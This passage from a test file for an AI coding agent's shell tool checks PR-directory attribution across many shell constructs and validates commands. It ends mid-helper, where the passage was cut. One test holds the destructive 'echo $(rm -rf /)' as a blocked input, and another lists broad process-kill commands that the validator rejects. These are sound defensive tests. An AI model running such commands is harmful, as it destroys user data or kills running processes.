        // The sole executed create is the outer one in the worktree, so counting
        // the dormant create would wrongly fall back and lose that binding.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('still flags a create inside a subshell function that is called', async () => {
        //
        // 日本語
        // 対照実験: helper はサブシェル内で「呼ばれる」ので、その create は移動したサブシェルのディレクトリで実行され、フォールバック通知を出さなければならない。
        // Control: helper IS called in the subshell, so its create executes in
        // the moving subshell's directory and must surface the fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }; helper); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('ignores a subshell create when the only call site is inside another uncalled function', async () => {
        //
        // 日本語
        // helper も unused も呼ばれない。unused の休眠中の本体にある `helper` 呼び出しは実行可能な呼び出し箇所ではないので、
        // helper の create は実行されない。実行される create は外側の worktree 内のものだけで、通知なしで紐付きを保つ。
        // Neither helper nor unused is called; the `helper` call inside unused's
        // dormant body is not an executable call site, so helper's create does
        // not execute. The sole executed create is the outer one in the
        // worktree, which keeps its binding with no notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }; unused() { helper; }); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('still flags a subshell create when a called wrapper transitively invokes the function', async () => {
        //
        // 日本語
        // 対照実験: wrapper は「呼ばれる」ので、その本体の `helper` 呼び出しは実行可能な呼び出し箇所。helper の create は
        // 移動したサブシェル内で実行され、フォールバック通知を出さなければならない。
        // Control: wrapper IS called, so the `helper` call in its body is an
        // executable call site; helper's create executes in the moving subshell
        // and must surface the fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }; wrapper() { helper; }; wrapper); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      // 【補足】`git worktree add` で新しい worktree を作ってから cd するケース。実行前スナップショットの時点では
      // その worktree が存在しないため判定できず、どんな書き方でも安全側（通知付きフォールバック）になることを確認。
      it.each([
        'git "worktree" add /test/dir/new -b fix/w',
        "git worktree 'add' /test/dir/new -b fix/w",
        '{ git worktree add /test/dir/new -b fix/w; }',
        'if true; then git worktree add /test/dir/new -b fix/w; fi',
        '( git worktree add /test/dir/new -b fix/w )',
      ])('fails closed for a worktree creation spelled %s', async (prefix) => {
        //
        // 日本語
        // R3-4: 引用符付きのサブコマンドや、（複合文・if・サブシェルで）包まれた worktree 作成も、
        // 素の書き方と同じ「安全側に失敗する」ガードに到達しなければならない。
        // R3-4: quoted subcommands and wrapped (compound/if/subshell) worktree
        // creation must reach the same fail-closed guard as the plain spelling.
        mockCreatedPr(77);
        const result = await runShell(
          `${prefix} && cd /test/dir/new && gh pr create --fill`,
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not stop on a quoted executable that merely names gh pr create', async () => {
        //
        // 日本語
        // `'gh; gh pr create'` は存在しない（引用符付きの）プログラム名であり gh ではない。command_name をそのまま
        // コピーすると、引用符を考慮しない関門がその中に create を見つけて起動ディレクトリで走査を止めてしまい、
        // worktree での本当の create は通知もなく紐付かなかった。
        // `'gh; gh pr create'` is a nonexistent quoted program, not gh. Copying
        // the command_name verbatim let the quote-blind gate find a create
        // inside it and stop the walk at launch; the real create in the
        // worktree then went unbound with no notice.
        mockCreatedPr(77);
        await runShell(
          "'gh; gh pr create' 2>/dev/null; cd /test/dir/nested && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      // 【補足】GH_REPO / --repo / GITHUB_REPOSITORY による対象リポジトリ指定の扱いを確認するテスト群。
      // GH_REPO は gh が解釈する環境変数だが、GITHUB_REPOSITORY（GitHub Actions 用）は gh の上書き指定ではない。
      it('keeps a quoted same-repo GH_REPO attribution in the worktree', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd /test/dir/nested && GH_REPO='o/r' gh pr create --fill",
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('gives an explicit repo flag precedence over GH_REPO', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd /test/dir/nested && GH_REPO='other/r' gh pr create --repo o/r --fill",
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('does not treat GITHUB_REPOSITORY as a gh repo override', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd /test/dir/nested && GITHUB_REPOSITORY='other/r' gh pr create --fill",
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir/nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('accepts a parent repo flag in a fork worktree', async () => {
        //
        // 日本語
        // gh はフォークのチェックアウトを、解決先（resolved）と親（parent）の両方の識別に帰属させる。
        // 親を明示した --repo も同じ帰属ファミリーであり、起動ディレクトリへ向け直す理由にはならない。
        // gh attributes fork checkouts to both resolved and parent identities;
        // an explicit parent --repo is still the same attribution family, not
        // a reason to re-point at the launch directory.
        fetchAttributionRepoKeysMock.mockResolvedValue({
          resolved: 'github.com/fork/r',
          parent: 'github.com/o/r',
        });
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create --repo o/r --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      // 【補足】引用符付きのパス（空白を含むものも）を正しくデコードして cd 先を解決できることを確認。
      it('resolves a double-quoted literal path', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd "/test/dir/with space" && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'with space'));
      });

      it('resolves a single-quoted literal path', async () => {
        //
        // 日本語
        // tree-sitter（構文解析ライブラリ）は単一引用符を `string` ではなく `raw_string` として表す。これを拒否していたため、
        // この PR が修正対象とするコマンドの普通の単一引用符表記が、二重引用符表記では動くのに紐付かなかった。
        // tree-sitter spells single quotes as `raw_string`, not `string`.
        // Rejecting it left the ordinary single-quoted spelling of the very
        // command this PR fixes unbound while the double-quoted one worked.
        mockCreatedPr(77);
        await runShell("cd '/test/dir/nested' && gh pr create --fill", PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('resolves a single-quoted literal path containing a space', async () => {
        mockCreatedPr(77);
        await runShell(
          "cd '/test/dir/with space' && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'with space'));
      });

      // 【補足】引用符内の文字列に「gh pr create」が含まれても、それを実行と誤認しないことを確認（なりすまし対策）。
      it('ignores a create mentioned inside a quoted argument', async () => {
        //
        // 日本語
        // 実行条件の関門は引用符を追跡せずに区切り文字で分割するので、printf の生テキストには `gh pr create` で始まる
        // セグメントが含まれる。それを受け入れると、本当の create が worktree で実行されているのに、
        // 起動ディレクトリで走査を止めてしまっていた。
        // The execution gate splits on separators without tracking quotes, so
        // the printf's raw text contains a segment starting `gh pr create`.
        // Accepting it stopped the walk at the launch directory while the
        // real create ran in the worktree.
        mockCreatedPr(77);
        await runShell(
          "printf 'example; gh pr create' >/dev/null; cd /test/dir/nested && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('ignores a create mentioned inside a quoted assignment value', async () => {
        //
        // 日本語
        // 同じなりすましを、引数ではなく代入の値自体で行うケース。引数だけをサニタイズしても、この経路は開いたままだった。
        // Same forgery through the assignment's own value rather than an
        // argument: sanitising arguments alone left this path open.
        mockCreatedPr(77);
        await runShell(
          "X='; gh pr create' printf hi >/dev/null; cd /test/dir/nested && gh pr create --fill",
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('still recognises a create carrying an inline credential', async () => {
        //
        // 日本語
        // サニタイズによって、普通のインライントークン表記が失われてはならない。代入には区切り文字がないので、
        // 関門の前置部分として残る。認証情報は検証用の呼び出しにも届く必要があるので、ここでの env 引数は
        // いつもの undefined ではなく上書き重ね（overlay）になる。
        // Sanitising must not cost the ordinary inline-token spelling: the
        // assignment has no separator, so it survives as a gate prefix. The
        // credential also has to reach the verification legs, so the env
        // argument is an overlay here rather than the usual undefined.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && GH_TOKEN=abc gh pr create --fill',
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir', 'nested'),
          expect.objectContaining({ GH_TOKEN: 'abc' }),
        );
        expectBound(77);
      });

      it('still recognises a create carrying an expanded credential', async () => {
        //
        // 日本語
        // 代入を素のトークンにサニタイズすると `X gh pr create` となり、関門はもう認識しない。そのため展開を含む
        // 認証情報で、サニタイズ前のテキストなら得られていた紐付けが失われていた。代入の形は残し、値だけを置き換える必要がある。
        // Sanitising the assignment to a bare token produced `X gh pr
        // create`, which the gate no longer recognises — so an expanded
        // credential lost a binding the unsanitised text used to make. The
        // assignment shape has to survive; only its value is replaced.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && GH_TOKEN=$PR_REVIEW_TEST_TOKEN gh pr create --fill',
          PR_77,
        );
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          resolved('/test/dir', 'nested'),
          expect.any(Object),
        );
        expectBound(77);
      });

      it('resolves through a comment between the cd and the create', async () => {
        //
        // 日本語
        // tree-sitter はコメントを `&&` とコマンドの間の名前付き子ノードとして保持する。それを文として扱うと
        // 保留中の演算子を消費してしまい、bash では成功した cd の下で create が動くのに、証明不能に見えていた。
        // tree-sitter keeps the comment as a named child between `&&` and
        // the command. Treating it as a statement consumed the pending
        // operator, so the create looked unproven even though bash runs it
        // under the successful cd.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && # create the PR below\ngh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      // 【補足】pushd も cd と同様にディレクトリを移動するものとして扱うことを確認。
      it('resolves pushd like cd', async () => {
        mockCreatedPr(77);
        await runShell('pushd /test/dir/nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      // 【補足】create より後の cd は create の実行ディレクトリに影響しないので無視されることを確認。
      it('ignores a cd after the create', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create --fill && cd /elsewhere',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      // 【補足】`gh pr create || gh pr view` の形でも、最初の create の時点のディレクトリで判定することを確認。
      it('stops at the first create before a || retry tail', async () => {
        mockCreatedPr(77);
        await runShell(`cd /test/dir/nested && ${CREATE_OR_VIEW}`, PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('does not treat a cd inside a pipeline as moving the directory', async () => {
        //
        // 日本語
        // パイプラインの分岐は `dir` を変えずに返す。bash は各要素をサブシェルで実行するため。create が要素の「外」にあると
        // その戻り値が観測可能になる: 要素の結果を引き継ぐとサブシェルのディレクトリに帰属させてしまい、
        // 親コミットで行っていた起動ディレクトリでの紐付けを失う。
        // The pipeline arm returns `dir` unchanged because bash runs elements
        // in subshells. With the create OUTSIDE the element, that return value
        // is observable: threading the element's result would attribute in the
        // subshell's directory and lose the launch binding the parent made.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir/nested | cat && gh pr create --fill',
          PR_77,
        );

        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      // 【補足】ディレクトリを変えない／起動ディレクトリに戻るだけのコマンドでは通知を出さないことを確認。
      it('emits no notice when the command never changes directory', async () => {
        mockCreatedPr(77);
        const result = await runShell('gh pr create --fill', PR_77);
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('emits no notice when the cd lands back on the launch directory', async () => {
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('normalises a trailing slash in the directory param at the separator arms', async () => {
        //
        // 日本語
        // R2-1: `cwd` は directory パラメータの生の値だが、リテラルの cd 先は path.resolve で結合される。
        // `;` で生の比較をすると移動をでっち上げ、同じディレクトリのコマンドに対して対処が必要そうな通知を出してしまう。
        // 両方の gh 呼び出しには、パラメータが指定されたとおりの値で渡らなければならない。
        // R2-1: `cwd` is the raw directory param, while a literal cd target is
        // joined with path.resolve. A raw compare at `;` would invent a move
        // and emit an actionable-looking notice for a same-directory command.
        // Both gh legs must still receive the parameter exactly as supplied.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir; gh pr create --fill',
          PR_77,
          0,
          { directory: '/test/dir/' },
        );

        await expectAttributedIn('/test/dir/');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('emits no notice for a || branch whose left never moves', async () => {
        //
        // 日本語
        // create の「実行」は条件付きだが、その「ディレクトリ」は条件付きではない: 何も移動していないので、
        // 起動ディレクトリで実行される。これを不透明扱いにすると、起きていないディレクトリ変更を主張することになる。
        // The create's execution is conditional, but its directory is not:
        // nothing moved, so it still runs in the launch directory. Calling
        // this opaque would claim a directory change that never happened.
        mockCreatedPr(77);
        const result = await runShell('false || gh pr create --fill', PR_77);
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      // 【補足】cd 先を静的に証明できない様々なコマンド形（変数展開、チルダ、cd -、glob、popd、||、env -C、sudo -D、
      // eval/source、CDPATH、`;` 区切り、関数による上書き、ネストしたシェル、DEBUG trap、worktree 作成など）では、
      // すべて「通知付きで起動ディレクトリにフォールバック」することを確認する一覧テスト。
      it.each([
        ['an expansion target', 'cd $WORKTREE && gh pr create --fill'],
        ['a tilde target', 'cd ~/worktree && gh pr create --fill'],
        ['a bare cd', 'cd && gh pr create --fill'],
        ['the previous-directory form', 'cd - && gh pr create --fill'],
        ['a glob target', 'cd /test/dir/* && gh pr create --fill'],
        ['popd', 'cd /test/dir/nested && popd && gh pr create --fill'],
        [
          'a pushd stack rotation',
          'cd /test/dir/nested && pushd +1 && gh pr create --fill',
        ],
        ['a || branch', 'cd /elsewhere || gh pr create --fill'],
        ['an env --chdir wrapper', 'env -C /elsewhere gh pr create --fill'],
        ['a sudo --chdir wrapper', 'sudo -D /elsewhere gh pr create --fill'],
        [
          'a control-flow body that moves',
          'if true; then cd /elsewhere; fi; gh pr create --fill',
        ],
        // eval/source/. run code in THIS shell, so the directory can move
        // without a target appearing anywhere in the command text. Found by
        // the adversarial probe: the create really ran in the worktree while
        // attribution stayed on the launch repo, with no notice at all.
        // 日本語: eval/source/. は「この」シェルでコードを実行するので、コマンド文字列のどこにも移動先が現れずにディレクトリが
        // 動き得る。敵対的な検査で発見: create は実際には worktree で動いたのに、帰属は起動リポジトリのままで通知も一切なかった。
        ['an eval that moves', 'eval "cd /elsewhere" && gh pr create --fill'],
        ['a sourced script', 'source ./move.sh && gh pr create --fill'],
        ['a dot-sourced script', '. ./move.sh && gh pr create --fill'],
        [
          'a function body that evals',
          'f() { eval "$1"; }; f "cd /elsewhere"; gh pr create --fill',
        ],
        // CDPATH reroutes a relative cd through its entries before the
        // working directory, so `cd sub` need not land in ./sub.
        // 日本語: CDPATH は相対パスの cd を作業ディレクトリより先にその登録先経由で解決させるので、`cd sub` が ./sub に着くとは限らない。
        [
          'a CDPATH leading assignment',
          'CDPATH=/elsewhere cd sub && gh pr create --fill',
        ],
        [
          'a CDPATH export',
          'export CDPATH=/elsewhere; cd sub && gh pr create --fill',
        ],
        // A directory may only be carried across `&&`, which proves the cd
        // succeeded. These separators all let the create run while the cd
        // was skipped, failed, or confined to a background subshell — the
        // parent commit bound them and an unconditional fold stopped doing
        // so, which is a regression rather than a coverage gap.
        // 日本語: ディレクトリを引き継げるのは、cd の成功を証明する `&&` を挟む場合だけ。以下の区切りではどれも、cd がスキップ・失敗・
        // バックグラウンドのサブシェルに閉じ込められても create は動く。親コミットはこれらを紐付けており、無条件に畳み込む
        // 実装はそれをやめてしまった。これは網羅の不足ではなく退行（regression）である。
        [
          'a skipped cd before a semicolon',
          'false && cd /test/dir/nested; gh pr create --fill',
        ],
        [
          'a cd that may have failed',
          'cd /test/dir/missing; gh pr create --fill',
        ],
        [
          'a backgrounded cd',
          'cd /test/dir/nested & wait; gh pr create --fill',
        ],
        [
          'a semicolon-separated cd',
          'cd /test/dir/nested; gh pr create --fill',
        ],
        ['a newline-separated cd', 'cd /test/dir/nested\ngh pr create --fill'],
        // `||` is ambiguous in both directions: the right branch runs only
        // when the left failed, so a cd there may never execute. The inner
        // OR-list succeeds through `true`, the outer `&&` then runs the
        // create in the launch directory, and carrying the skipped cd would
        // query the worktree.
        // 日本語: `||` はどちらの方向にも曖昧: 右側は左側が失敗したときだけ実行されるので、そこにある cd は実行されないかもしれない。
        // 内側の OR リストは `true` で成功し、外側の `&&` が起動ディレクトリで create を実行する。スキップされた cd を引き継ぐと
        // worktree を問い合わせてしまう。
        [
          'a cd in the right branch of an OR-list',
          'true || cd /test/dir/nested && gh pr create --fill',
        ],
        // bash pushes without moving for `-n`; and a same-named function
        // shadows the builtin with a no-op, so `cd <wt>` does not move.
        // 日本語: bash は `-n` 指定時はスタックに積むだけで移動しない。また同名の関数は組み込みコマンドを何もしない関数で
        // 上書きするので、`cd <wt>` は移動しない。
        [
          'pushd -n which only pushes the stack',
          'pushd -n /test/dir/nested && gh pr create --fill',
        ],
        [
          'a function that shadows cd',
          'cd() { :; }; cd /test/dir/nested && gh pr create --fill',
        ],
        [
          'a function that shadows gh itself',
          'gh() { command gh "$@"; }; cd /test/dir/nested && gh pr create --fill',
        ],
        [
          'a compound-statement function shadow',
          '{ cd() { :; }; }; cd /test/dir/nested && gh pr create --fill',
        ],
        // R1-1: unmodelled execution contexts can move a different shell (or
        // hide which builtin actually runs), so launch attribution must stay
        // conservative and visible instead of silently resolving nothing.
        // 日本語: R1-1: モデル化していない実行文脈は別のシェルを動かす（あるいは実際にどの組み込みコマンドが動くか隠す）
        // 可能性があるので、起動ディレクトリへの帰属は黙って何も解決しないのではなく、保守的かつ目に見える形にする。
        [
          'a builtin cd prefix',
          'builtin cd /test/dir/nested && gh pr create --fill',
        ],
        [
          'a command cd prefix',
          'command cd /test/dir/nested && gh pr create --fill',
        ],
        ['a time cd prefix', 'time cd /test/dir/nested && gh pr create --fill'],
        [
          'a command env chdir create',
          'command env -C /elsewhere gh pr create --fill',
        ],
        [
          'a nested shell create',
          'bash -c "cd /test/dir/nested && gh pr create --fill"',
        ],
        [
          'a lastpipe cd',
          'shopt -s lastpipe; echo ok | cd /test/dir/nested; gh pr create --fill',
        ],
        [
          'a DEBUG trap that moves',
          "trap 'cd /test/dir/nested' DEBUG; :; gh pr create --fill",
        ],
        [
          'a worktree created before its snapshot',
          'git worktree add /test/dir/new -b fix/w && cd /test/dir/new && gh pr create --fill',
        ],
      ])('falls back with a notice for %s', async (_label, command) => {
        mockCreatedPr(77);
        const result = await runShell(command, PR_77);
        expectOpaqueFallback(result);
      });

      it('still resolves an absolute cd when CDPATH is set', async () => {
        //
        // 日本語
        // CDPATH は相対パスの移動先にしか影響しない。絶対パスまで拒否すると、走査処理がまだ証明できる紐付けを失う。
        // CDPATH only affects relative targets; refusing an absolute one
        // would lose a binding the walk can still prove.
        mockCreatedPr(77);
        const result = await runShell(
          'CDPATH=/elsewhere cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('does not treat executing a script as moving the directory', async () => {
        //
        // 日本語
        // `./move.sh` は子シェルで実行されるので、こちらを移動させることはできない。移動させられるのは source した場合だけ。
        // 実行を問題視すると、起こり得ないディレクトリ変更について通知を出してしまう。
        // `./move.sh` runs in a child shell and cannot move us; only sourcing
        // it can. Flagging execution would emit a notice about a directory
        // change that cannot happen.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir/nested && ./move.sh && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir', 'nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      // 【補足】create が失敗した（exit 1）なら紐付けの関門に到達しないので、通知も出さないことを確認。
      it('emits no notice when the create failed', async () => {
        const result = await runShell(
          'cd $WORKTREE && gh pr create --fill',
          'error: no commits\n',
          1,
        );
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });
    });
  });

  // 【補足】isCommandAllowed（../utils/shell-utils.ts）が、設定（coreTools / permissions.deny）に応じて
  // コマンドの許可・拒否を判定することの簡単な確認。
  describe('isCommandAllowed', () => {
    it('should allow a command if no restrictions are provided', async () => {
      (mockConfig.getCoreTools as Mock).mockReturnValue(undefined);
      (mockConfig.getPermissionsDeny as Mock).mockReturnValue(undefined);
      expect((await isCommandAllowed('ls -l', mockConfig)).allowed).toBe(true);
    });

    it('should block a command with command substitution using $()', async () => {
      expect(
        (await isCommandAllowed('echo $(rm -rf /)', mockConfig)).allowed,
      ).toBe(false);
    });
  });

  // 【補足】build()（= validateToolParams によるパラメータ検証 + ShellToolInvocation の生成）のテスト。
  // 実行前に弾くべき入力（空コマンド、相対パス、スキルディレクトリ内での実行、理由なしの sleep、
  // qwen-code 自身を殺しかねない kill など）を検証する。validate はエラー文字列か null を返す。
  describe('build', () => {
    const SKILLS_DIR_ERROR =
      'Explicitly running shell commands from within the user skills directory is not allowed. Please use absolute paths for command parameter instead.';
    const validate = (command: string) =>
      shellTool.validateToolParams({ command, is_background: false });

    it('should return an invocation for a valid command', async () => {
      expect(build('ls -l')).toBeDefined();
    });

    // 【補足】it.each<[...]> のジェネリクスで、表の各行の型（タイトル, コマンド, パラメータ, 期待メッセージ）を指定している。
    it.each<[string, string, Partial<ShellToolParams>, string]>([
      [
        'should throw an error for an empty command',
        ' ',
        {},
        'Command cannot be empty.',
      ],
      [
        'should throw an error for a relative directory path',
        'ls',
        { directory: 'rel/path' },
        'Directory must be an absolute path.',
      ],
      [
        'should throw an error for a directory within the user skills directory',
        'ls',
        { directory: '/test/dir/.qwen/skills/my-skill' },
        SKILLS_DIR_ERROR,
      ],
      [
        'should throw an error for the user skills directory itself',
        'ls',
        { directory: '/test/dir/.qwen/skills' },
        SKILLS_DIR_ERROR,
      ],
      [
        'should resolve directory path before checking user skills directory',
        'ls',
        { directory: '/test/dir/.qwen/skills/../skills/my-skill' },
        SKILLS_DIR_ERROR,
      ],
    ])('%s', async (_title, command, params, message) => {
      expect(() => build(command, params)).toThrow(message);
    });

    // 【補足】sleep はエージェントが無駄に待つ原因になるため既定でブロックされる。意図的な sleep は
    // 末尾に `# intentional-sleep: <理由>` コメントを付ければ許可される（エスケープハッチ）。
    it('should mention the intentional sleep escape hatch when blocking sleep', async () => {
      expect(validate('sleep 5')).toContain('intentional-sleep:');
    });

    it('should explain rejected intentional sleep comments', async () => {
      const shortReasonError = validate('sleep 5 # intentional-sleep: wait');
      const overCapError = validate(
        'sleep 601s # intentional-sleep: wait for MCP rate limit reset',
      );

      expect(shortReasonError).toContain('reason is too short');
      expect(shortReasonError).not.toContain('add a trailing comment like');
      expect(overCapError).toContain('foreground sleeps over 10 minutes');
      expect(overCapError).not.toContain('add a trailing comment like');
    });

    it('should allow sleep with a valid intentional sleep comment', async () => {
      expect(
        validate('sleep 5 # intentional-sleep: wait for MCP rate limit reset'),
      ).toBeNull();
    });

    // 【補足】`killall node` などは qwen-code 自身（Node.js プロセス）も終了させてしまうため拒否する。
    it('should reject broad kill commands that can terminate qwen-code', async () => {
      for (const command of [
        'taskkill /F /IM node.exe',
        'killall node',
        'pkill -f qwen-code',
      ]) {
        expect(() => build(command)).toThrow(
          'Blocked: this command may terminate the running qwen-code process',
        );
      }
    });

    // 【補足】PID を指定した個別の kill は許可されることを確認。
    it('should allow targeted process kills', async () => {
      expect(validate('taskkill /PID 1234 /F')).toBeNull();
      expect(validate('kill 1234')).toBeNull();
    });

    it('should guide model to split and use intentional-sleep for sleep chains', async () => {
      const error = validate('sleep 5 && echo ok');

      expect(error).toContain('Split into two calls');
      expect(error).toContain('intentional-sleep:');
      expect(error).toContain('reason');
    });

    it('should return an invocation for a valid absolute directory path', async () => {
      (mockConfig.getWorkspaceContext as Mock).mockReturnValue(
        createMockWorkspaceContext('/test/dir', ['/another/workspace']),
      );
      expect(build('ls', { directory: '/test/dir/subdir' })).toBeDefined();
    });

    // 【補足】is_background のときは表示用説明に [background] が付くことを確認。
    it('should include background indicator in description when is_background is true', async () => {
      const invocation = build('npm start', { is_background: true });
      expect(invocation.getDescription()).toContain('[background]');
    });

    it('should not include background indicator in description when is_background is false', async () => {
      expect(build('npm test').getDescription()).not.toContain('[background]');
    });

    // 【補足】LLM が is_background を文字列 "true"/"False" などで送ってきても boolean として解釈されることを確認
    // （LLM の出力は型が揺れるため、寛容に受け付ける必要がある）。
    describe('is_background parameter coercion', () => {
      it.each([
        ['should accept string "true" as boolean true', 'npm run dev', 'true'],
        [
          'should accept string "false" as boolean false',
          'npm run build',
          'false',
        ],
        ['should accept string "True" as boolean true', 'npm run dev', 'True'],
        [
          'should accept string "False" as boolean false',
          'npm run build',
          'False',
        ],
      ])('%s', async (_title, command, flag) => {
        const invocation = build(command, {
          is_background: flag as unknown as boolean,
        });
        expect(invocation).toBeDefined();
        if (flag.toLowerCase() === 'true') {
          expect(invocation.getDescription()).toContain('[background]');
        } else {
          expect(invocation.getDescription()).not.toContain('[background]');
        }
      });
    });
  });

  // 【補足】execute() のテスト群。ツールの中心となる実行処理で、出力整形・終了コード・中断・タイムアウト・
  // sed 編集の模擬・ストリーミング・切り詰め・git/gh の帰属表示・バックグラウンド昇格などを検証する。
  // ここで定義するヘルパー（runFg / runBg / settle など）で「実行開始 → 結果を resolve → ツール結果を得る」を簡潔にしている。
  describe('execute', () => {
    const mockAbortSignal = new AbortController().signal;

    // 【補足】既定では output: 'Success' で正常終了させる。
    const resolveShellExecution = (
      result: Partial<ShellExecutionResult> = {},
    ) => {
      resolveExecutionPromise(
        shellResult({
          rawOutput: Buffer.from(result.output || ''),
          output: 'Success',
          ...result,
        }),
      );
    };

    /** Settles the pending spawn with `shellResult(result)`; returns `promise`. （保留中の spawn を `shellResult(result)` で決着させ、`promise` を返す。） */
    const settle = (
      promise: Promise<ToolResult>,
      result: Partial<ShellExecutionResult> = {},
    ) => {
      resolveExecutionPromise(shellResult(result));
      return promise;
    };

    //
    // 日本語
    // `command` をフォアグラウンドで実行し（`params` は build に追加される）、必要なら先に偽の時間を進めてから、
    // `result` で決着させる。
    // Runs `command` in the foreground (`params` extend the build), optionally
    // advancing fake time first, then settles it with `result`.
    const runFg = async (
      command: string,
      result: Partial<ShellExecutionResult> = {},
      {
        advanceMs,
        ...params
      }: Partial<ShellToolParams> & { advanceMs?: number } = {},
    ) => {
      const promise = build(command, params).execute(mockAbortSignal);
      if (advanceMs !== undefined) await vi.advanceTimersByTimeAsync(advanceMs);
      resolveShellExecution(result);
      return promise;
    };

    /** Runs `command` in the foreground to a clean exit; returns the command the service spawned. （`command` をフォアグラウンドで正常終了まで実行し、サービスが実際に spawn したコマンドを返す。） */
    // 【補足】shell.ts は実行前にコマンドを書き換える（例: git commit に Co-authored-by を足す）ことがあるので、
    // 実際に渡されたコマンド文字列を検証するために使う。
    const spawnedCommand = async (
      command: string,
      { waitForSpawn = false } = {},
    ) => {
      const promise = build(command).execute(mockAbortSignal);
      if (waitForSpawn) {
        await vi.waitFor(() =>
          expect(mockShellExecutionService).toHaveBeenCalled(),
        );
      }
      await settle(promise);
      return mockShellExecutionService.mock.calls[0][0] as string;
    };

    //
    // 日本語
    // `git commit -m "x"` を（`output` 付きで）exit 0 まで実行し、attachCommitAttribution のノート失敗分岐を通す:
    // HEAD が AI 帰属のファイル 1 つに対するコミット 1 つ分進み、その後ノートのペイロード構築が `message` を投げる。
    // 【補足】AI が編集したファイルの情報を git notes として残す機能の、失敗時の警告を検証するための準備関数。
    // Runs `git commit -m "x"` to exit 0 (with `output`) through the
    // attachCommitAttribution note-failure branch: HEAD moves one commit over
    // one AI-attributed file, then building the note payload throws `message`.
    const commitWithNoteFailure = async (message: string, output = '') => {
      const preSha = 'a'.repeat(40);
      const postSha = 'b'.repeat(40);
      // 日本語: ノート処理の git 調査は childProcess.execFile を通る。
      // The note path's git probes go through childProcess.execFile.
      mockExecFile.mockImplementation(
        (
          _file: unknown,
          args: unknown,
          _options: unknown,
          callback: (
            error: Error | null,
            stdout: string,
            stderr: string,
          ) => void,
        ) => {
          const joined = (args as string[]).join(' ');
